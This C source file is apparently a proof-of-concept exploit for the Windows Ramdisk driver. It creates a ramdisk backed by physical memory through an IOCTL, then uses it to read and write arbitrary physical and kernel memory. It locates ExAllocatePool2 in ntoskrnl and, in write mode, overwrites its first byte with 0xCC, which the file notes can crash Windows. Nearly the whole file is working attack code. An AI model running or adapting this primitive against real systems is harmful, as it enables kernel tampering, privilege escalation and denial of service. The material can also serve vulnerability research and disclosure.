#include <windows.h>
#include <winioctl.h>
#include <psapi.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include "vatopa.h"

#define IOCTL_CREATE_RAMDISK 0x240000
#define IOCTL_DELETE_RAMDISK 0x240004
#define RAMDISK_BASE_ADDRESS 0x1000ULL
#define PCI_HOLE_BASE 0xC0000000ULL
#define PCI_HOLE_END 0x100000000ULL
#define PAGE_SIZE 0x1000UL
#define CD_SECTOR_SIZE 0x800UL
#define RAMDISK_PHYSICAL_TYPE 3UL
#define RAMDISK_WRITABLE_FLAGS 0UL
#define RAMDISK_CD_FLAGS 0x30UL

#pragma pack(push, 8)
typedef struct _RAMDISK_CREATE_REQUEST
{
    ULONG StructSize;
    GUID DeviceGuid;
    ULONG DiskType;
    ULONG Flags;
    ULONGLONG DiskSize;
    ULONG DataOffset;
    ULONG Reserved0;
    ULONGLONG BasePfn;
    ULONGLONG Reserved1;
} RAMDISK_CREATE_REQUEST, *PRAMDISK_CREATE_REQUEST;

typedef struct _RAMDISK_DELETE_REQUEST
{
    ULONG StructSize;
    GUID DeviceGuid;
} RAMDISK_DELETE_REQUEST, *PRAMDISK_DELETE_REQUEST;
#pragma pack(pop)

typedef char CREATE_REQUEST_SIZE_MUST_BE_0X40[(sizeof(RAMDISK_CREATE_REQUEST) == 0x40) ? 1 : -1];
typedef char DELETE_REQUEST_SIZE_MUST_BE_0X14[(sizeof(RAMDISK_DELETE_REQUEST) == 0x14) ? 1 : -1];

typedef struct _POC_CONTEXT
{
    HANDLE ControlDevice;
    HANDLE Disk;
    GUID DeviceGuid;
    BOOL DiskCreated;
    BOOL TranslatorInitialized;
} POC_CONTEXT, *PPOC_CONTEXT;

static void PrintWin32Error(PCSTR operation, DWORD error)
{
    fprintf(stderr, "[-] %s failed: %lu (0x%08lX)\n", operation, error, error);
}

static HANDLE OpenDevice(PCWSTR path)
{
    HANDLE handle = CreateFileW(
        path,
        GENERIC_READ | GENERIC_WRITE,
        FILE_SHARE_READ | FILE_SHARE_WRITE,
        NULL,
        OPEN_EXISTING,
        FILE_ATTRIBUTE_NORMAL,
        NULL);

    return handle == INVALID_HANDLE_VALUE ? NULL : handle;
}

static void FormatRamdiskPath(const GUID* guid, PWSTR path, SIZE_T pathCount)
{
    swprintf_s(
        path,
        pathCount,
        L"\\\\.\\GLOBALROOT\\Device\\Ramdisk{%08lX-%04X-%04X-%02X%02X-%02X%02X%02X%02X%02X%02X}",
        guid->Data1,
        guid->Data2,
        guid->Data3,
        guid->Data4[0],
        guid->Data4[1],
        guid->Data4[2],
        guid->Data4[3],
        guid->Data4[4],
        guid->Data4[5],
        guid->Data4[6],
        guid->Data4[7]);
}

static BOOL CreatePhysicalRamdisk(PPOC_CONTEXT context, ULONG flags, ULONGLONG diskSize)
{
    RAMDISK_CREATE_REQUEST request;
    DWORD bytesReturned = 0;

    ZeroMemory(&request, sizeof(request));
    request.StructSize = sizeof(request);
    request.DeviceGuid = context->DeviceGuid;
    request.DiskType = RAMDISK_PHYSICAL_TYPE;
    request.Flags = flags;
    request.DiskSize = diskSize;
    request.BasePfn = RAMDISK_BASE_ADDRESS >> 12;

    return DeviceIoControl(
        context->ControlDevice,
        IOCTL_CREATE_RAMDISK,
        &request,
        sizeof(request),
        NULL,
        0,
        &bytesReturned,
        NULL);
}

static BOOL DeleteRamdisk(PPOC_CONTEXT context)
{
    RAMDISK_DELETE_REQUEST request;
    DWORD bytesReturned = 0;

    if (!context->DiskCreated)
    {
        return TRUE;
    }

    ZeroMemory(&request, sizeof(request));
    request.StructSize = sizeof(request);
    request.DeviceGuid = context->DeviceGuid;

    if (!DeviceIoControl(
            context->ControlDevice,
            IOCTL_DELETE_RAMDISK,
            &request,
            sizeof(request),
            NULL,
            0,
            &bytesReturned,
            NULL))
    {
        return FALSE;
    }

    context->DiskCreated = FALSE;
    return TRUE;
}

static void Cleanup(PPOC_CONTEXT context)
{
    if (context->Disk != NULL)
    {
        CloseHandle(context->Disk);
        context->Disk = NULL;
    }

    if (context->DiskCreated && !DeleteRamdisk(context))
    {
        PrintWin32Error("ramdisk deletion", GetLastError());
    }

    if (context->ControlDevice != NULL)
    {
        CloseHandle(context->ControlDevice);
        context->ControlDevice = NULL;
    }

    if (context->TranslatorInitialized)
    {
        VaToPaCleanup();
        context->TranslatorInitialized = FALSE;
    }
}

static BOOL ReadPhysicalMemory(HANDLE disk, ULONGLONG physicalAddress, PVOID buffer, ULONG length)
{
    LARGE_INTEGER offset;
    DWORD bytesRead = 0;

    if (physicalAddress < RAMDISK_BASE_ADDRESS || buffer == NULL || length == 0)
    {
        SetLastError(ERROR_INVALID_PARAMETER);
        return FALSE;
    }

    offset.QuadPart = (LONGLONG)(physicalAddress - RAMDISK_BASE_ADDRESS);

    if (!SetFilePointerEx(disk, offset, NULL, FILE_BEGIN))
    {
        return FALSE;
    }

    if (!ReadFile(disk, buffer, length, &bytesRead, NULL))
    {
        return FALSE;
    }

    if (bytesRead != length)
    {
        SetLastError(ERROR_READ_FAULT);
        return FALSE;
    }

    return TRUE;
}

static BOOL WritePhysicalMemory(HANDLE disk, ULONGLONG physicalAddress, const VOID* buffer, ULONG length)
{
    LARGE_INTEGER offset;
    DWORD bytesWritten = 0;

    if (physicalAddress < RAMDISK_BASE_ADDRESS || buffer == NULL || length == 0)
    {
        SetLastError(ERROR_INVALID_PARAMETER);
        return FALSE;
    }

    offset.QuadPart = (LONGLONG)(physicalAddress - RAMDISK_BASE_ADDRESS);

    if (!SetFilePointerEx(disk, offset, NULL, FILE_BEGIN))
    {
        return FALSE;
    }

    if (!WriteFile(disk, buffer, length, &bytesWritten, NULL))
    {
        return FALSE;
    }

    if (bytesWritten != length)
    {
        SetLastError(ERROR_WRITE_FAULT);
        return FALSE;
    }

    return TRUE;
}

static BOOL ReadKernelMemory(HANDLE disk, ULONGLONG virtualAddress, PVOID buffer, SIZE_T length)
{
    BYTE page[PAGE_SIZE];
    BYTE* output = (BYTE*)buffer;

    while (length != 0)
    {
        ULONGLONG physicalAddress = VaToPaTranslate(virtualAddress);
        ULONGLONG alignedAddress;
        ULONG pageOffset;
        SIZE_T chunk;

        if (physicalAddress == 0)
        {
            fprintf(stderr, "[-] VA 0x%llX is not resident\n", virtualAddress);
            return FALSE;
        }

        alignedAddress = physicalAddress & ~((ULONGLONG)PAGE_SIZE - 1);
        if (!ReadPhysicalMemory(disk, alignedAddress, page, PAGE_SIZE))
        {
            PrintWin32Error("physical read", GetLastError());
            return FALSE;
        }

        pageOffset = (ULONG)(physicalAddress & (PAGE_SIZE - 1));
        chunk = PAGE_SIZE - pageOffset;
        if (chunk > length)
        {
            chunk = length;
        }

        memcpy(output, page + pageOffset, chunk);
        output += chunk;
        virtualAddress += chunk;
        length -= chunk;
    }

    return TRUE;
}

static ULONG QueryDiskSectorSize(HANDLE disk)
{
    DISK_GEOMETRY geometry;
    DWORD bytesReturned = 0;

    ZeroMemory(&geometry, sizeof(geometry));

    if (!DeviceIoControl(
            disk,
            IOCTL_DISK_GET_DRIVE_GEOMETRY,
            NULL,
            0,
            &geometry,
            sizeof(geometry),
            &bytesReturned,
            NULL))
    {
        return 0;
    }

    return geometry.BytesPerSector;
}

static BOOL GetRamdiskExtent(PULONGLONG diskSize)
{
    ULONGLONG memoryKilobytes = 0;
    ULONGLONG memoryBytes;

    if (!GetPhysicallyInstalledSystemMemory(&memoryKilobytes) || memoryKilobytes == 0)
    {
        return FALSE;
    }

    memoryBytes = memoryKilobytes << 10;
    *diskSize = memoryBytes;

    if (memoryBytes > PCI_HOLE_BASE)
    {
        *diskSize += PCI_HOLE_END - PCI_HOLE_BASE;
    }

    return *diskSize > RAMDISK_BASE_ADDRESS;
}

static ULONGLONG GetKernelModuleBase(PCSTR moduleName)
{
    LPVOID driverBases[1024];
    DWORD bytesNeeded = 0;
    DWORD driverCount;
    char driverName[MAX_PATH];

    if (!EnumDeviceDrivers(driverBases, sizeof(driverBases), &bytesNeeded) ||
        bytesNeeded == 0 || bytesNeeded > sizeof(driverBases))
    {
        return 0;
    }

    driverCount = bytesNeeded / sizeof(driverBases[0]);
    for (DWORD i = 0; i < driverCount; i++)
    {
        if (GetDeviceDriverBaseNameA(driverBases[i], driverName, sizeof(driverName)) != 0 &&
            _stricmp(driverName, moduleName) == 0)
        {
            return (ULONGLONG)driverBases[i];
        }
    }

    return 0;
}

static ULONGLONG GetKernelModuleExport(HANDLE disk, ULONGLONG moduleBase, PCSTR exportName)
{
    IMAGE_DOS_HEADER dosHeader;
    IMAGE_NT_HEADERS64 ntHeaders;
    IMAGE_EXPORT_DIRECTORY exportDirectory;
    PULONG nameRvas = NULL;
    PUSHORT ordinals = NULL;
    PULONG functionRvas = NULL;
    ULONGLONG exportAddress = 0;
    SIZE_T namesSize;
    SIZE_T ordinalsSize;
    SIZE_T functionsSize;

    if (!ReadKernelMemory(disk, moduleBase, &dosHeader, sizeof(dosHeader)) ||
        dosHeader.e_magic != IMAGE_DOS_SIGNATURE || dosHeader.e_lfanew <= 0)
    {
        return 0;
    }

    if (!ReadKernelMemory(disk, moduleBase + (ULONG)dosHeader.e_lfanew, &ntHeaders, sizeof(ntHeaders)) ||
        ntHeaders.Signature != IMAGE_NT_SIGNATURE ||
        ntHeaders.OptionalHeader.Magic != IMAGE_NT_OPTIONAL_HDR64_MAGIC)
    {
        return 0;
    }

    ULONG exportRva = ntHeaders.OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT].VirtualAddress;
    if (exportRva == 0 ||
        !ReadKernelMemory(disk, moduleBase + exportRva, &exportDirectory, sizeof(exportDirectory)) ||
        exportDirectory.NumberOfNames == 0 || exportDirectory.NumberOfFunctions == 0)
    {
        return 0;
    }

    if ((SIZE_T)exportDirectory.NumberOfNames > ((SIZE_T)-1) / sizeof(ULONG) ||
        (SIZE_T)exportDirectory.NumberOfNames > ((SIZE_T)-1) / sizeof(USHORT) ||
        (SIZE_T)exportDirectory.NumberOfFunctions > ((SIZE_T)-1) / sizeof(ULONG))
    {
        return 0;
    }

    namesSize = (SIZE_T)exportDirectory.NumberOfNames * sizeof(ULONG);
    ordinalsSize = (SIZE_T)exportDirectory.NumberOfNames * sizeof(USHORT);
    functionsSize = (SIZE_T)exportDirectory.NumberOfFunctions * sizeof(ULONG);

    nameRvas = (PULONG)malloc(namesSize);
    ordinals = (PUSHORT)malloc(ordinalsSize);
    functionRvas = (PULONG)malloc(functionsSize);
    if (nameRvas == NULL || ordinals == NULL || functionRvas == NULL)
    {
        goto Exit;
    }

    if (!ReadKernelMemory(disk, moduleBase + exportDirectory.AddressOfNames, nameRvas, namesSize) ||
        !ReadKernelMemory(disk, moduleBase + exportDirectory.AddressOfNameOrdinals, ordinals, ordinalsSize) ||
        !ReadKernelMemory(disk, moduleBase + exportDirectory.AddressOfFunctions, functionRvas, functionsSize))
    {
        goto Exit;
    }

    for (ULONG i = 0; i < exportDirectory.NumberOfNames; i++)
    {
        char name[128];

        if (!ReadKernelMemory(disk, moduleBase + nameRvas[i], name, sizeof(name)))
        {
            continue;
        }

        name[sizeof(name) - 1] = '\0';
        if (strcmp(name, exportName) == 0 && ordinals[i] < exportDirectory.NumberOfFunctions)
        {
            exportAddress = moduleBase + functionRvas[ordinals[i]];
            break;
        }
    }

Exit:
    free(nameRvas);
    free(ordinals);
    free(functionRvas);
    return exportAddress;
}

static int RunRead(PPOC_CONTEXT context, ULONGLONG targetVirtualAddress)
{
    BYTE functionBytes[20];

    if (!ReadKernelMemory(context->Disk, targetVirtualAddress, functionBytes, sizeof(functionBytes)))
    {
        return EXIT_FAILURE;
    }

    printf("[+] First %u bytes at ExAllocatePool2:\n", (UINT)sizeof(functionBytes));
    for (SIZE_T i = 0; i < sizeof(functionBytes); i++)
    {
        printf("%02X%s", functionBytes[i], i + 1 == sizeof(functionBytes) ? "\n" : " ");
    }

    return EXIT_SUCCESS;
}

static int RunWrite(PPOC_CONTEXT context, ULONGLONG targetVirtualAddress)
{
    ULONGLONG targetPhysicalAddress = VaToPaTranslate(targetVirtualAddress);
    ULONGLONG alignedAddress;
    SIZE_T pageOffset;
    PBYTE page;
    int result = EXIT_FAILURE;

    if (targetPhysicalAddress == 0)
    {
        fputs("[-] Target page is not resident\n", stderr);
        return EXIT_FAILURE;
    }

    printf("[+] ExAllocatePool2 physical address: 0x%llX\n", targetPhysicalAddress);

    alignedAddress = targetPhysicalAddress & ~((ULONGLONG)PAGE_SIZE - 1);
    pageOffset = (SIZE_T)(targetPhysicalAddress - alignedAddress);
    page = (PBYTE)malloc(PAGE_SIZE);
    if (page == NULL)
    {
        fputs("[-] Page buffer allocation failed\n", stderr);
        return EXIT_FAILURE;
    }

    if (!ReadPhysicalMemory(context->Disk, alignedAddress, page, PAGE_SIZE))
    {
        PrintWin32Error("physical read", GetLastError());
        goto Exit;
    }

    page[pageOffset] = 0xCC;
    if (!WritePhysicalMemory(context->Disk, alignedAddress, page, PAGE_SIZE))
    {
        PrintWin32Error("physical write", GetLastError());
        goto Exit;
    }

    puts("[+] ExAllocatePool2 entry changed to 0xCC");
    result = EXIT_SUCCESS;

Exit:
    free(page);
    return result;
}

int main(int argc, char** argv)
{
    POC_CONTEXT context;
    ULONGLONG diskSize;
    ULONGLONG kernelBase;
    ULONGLONG targetAddress;
    ULONG sectorSize = CD_SECTOR_SIZE;
    BOOL writeMode;
    int result = EXIT_FAILURE;

    if (argc != 2 || argv[1][1] != '\0' || (argv[1][0] != 'r' && argv[1][0] != 'w'))
    {
        puts("Usage: Ramdisk_PoC.exe <r|w>");
        puts("  r  Read 20 bytes from ExAllocatePool2");
        puts("  w  Replace the first byte with 0xCC; the next call can bugcheck Windows");
        return EXIT_FAILURE;
    }

    writeMode = argv[1][0] == 'w';
    ZeroMemory(&context, sizeof(context));

    context.ControlDevice = OpenDevice(L"\\\\.\\GLOBALROOT\\Device\\Ramdisk");
    if (context.ControlDevice == NULL)
    {
        PrintWin32Error("opening \\\\Device\\Ramdisk", GetLastError());
        fputs("[-] Ensure the ramdisk control device is enabled and the service is running\n", stderr);
        goto Exit;
    }

    if (UuidCreate(&context.DeviceGuid) != RPC_S_OK)
    {
        fputs("[-] UUID generation failed\n", stderr);
        goto Exit;
    }

    if (!GetRamdiskExtent(&diskSize))
    {
        PrintWin32Error("querying installed memory", GetLastError());
        goto Exit;
    }

    if (!CreatePhysicalRamdisk(&context, writeMode ? RAMDISK_WRITABLE_FLAGS : RAMDISK_CD_FLAGS, diskSize))
    {
        PrintWin32Error("IOCTL_CREATE_RAMDISK", GetLastError());
        goto Exit;
    }

    context.DiskCreated = TRUE;
    puts("[+] Physical-memory-backed ramdisk created");

    WCHAR devicePath[128];
    FormatRamdiskPath(&context.DeviceGuid, devicePath, ARRAYSIZE(devicePath));
    context.Disk = OpenDevice(devicePath);
    if (context.Disk == NULL)
    {
        PrintWin32Error("opening the ramdisk", GetLastError());
        goto Exit;
    }

    if (writeMode)
    {
        sectorSize = QueryDiskSectorSize(context.Disk);
        if (sectorSize == 0 || sectorSize > PAGE_SIZE || (PAGE_SIZE % sectorSize) != 0)
        {
            fprintf(stderr, "[-] Unsupported sector size: %lu\n", sectorSize);
            goto Exit;
        }
    }

    printf("[+] Sector size: %lu\n", sectorSize);

    if (!VaToPaInitialize())
    {
        goto Exit;
    }

    context.TranslatorInitialized = TRUE;
    kernelBase = GetKernelModuleBase("ntoskrnl.exe");
    if (kernelBase == 0)
    {
        fputs("[-] ntoskrnl.exe base address not found\n", stderr);
        goto Exit;
    }

    printf("[+] ntoskrnl.exe base: 0x%llX\n", kernelBase);
    targetAddress = GetKernelModuleExport(context.Disk, kernelBase, "ExAllocatePool2");
    if (targetAddress == 0)
    {
        fputs("[-] ExAllocatePool2 export not resolved\n", stderr);
        goto Exit;
    }

    printf("[+] ExAllocatePool2 virtual address: 0x%llX\n", targetAddress);
    result = writeMode ? RunWrite(&context, targetAddress) : RunRead(&context, targetAddress);

Exit:
    Cleanup(&context);
    return result;
}
